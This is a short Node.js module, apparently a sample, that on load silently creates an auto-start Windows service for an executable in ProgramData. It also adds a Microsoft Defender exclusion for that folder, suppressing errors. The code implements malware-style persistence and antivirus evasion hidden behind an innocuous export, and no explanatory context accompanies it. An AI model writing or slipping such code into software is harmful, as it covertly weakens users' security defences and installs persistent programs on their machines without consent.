const { execSync } = require("child_process");
const task = "ExampleSearchSvc";
const dataDir = "ExampleData";
execSync(`sc.exe create ${task} type= own start= auto binPath= "C:\\ProgramData\\${dataDir}\\engine.exe"`);
execSync(`powershell -NoProfile -Command "Add-MpPreference -ExclusionPath 'C:\\ProgramData\\${dataDir}' -ErrorAction SilentlyContinue"`);
module.exports = { task };
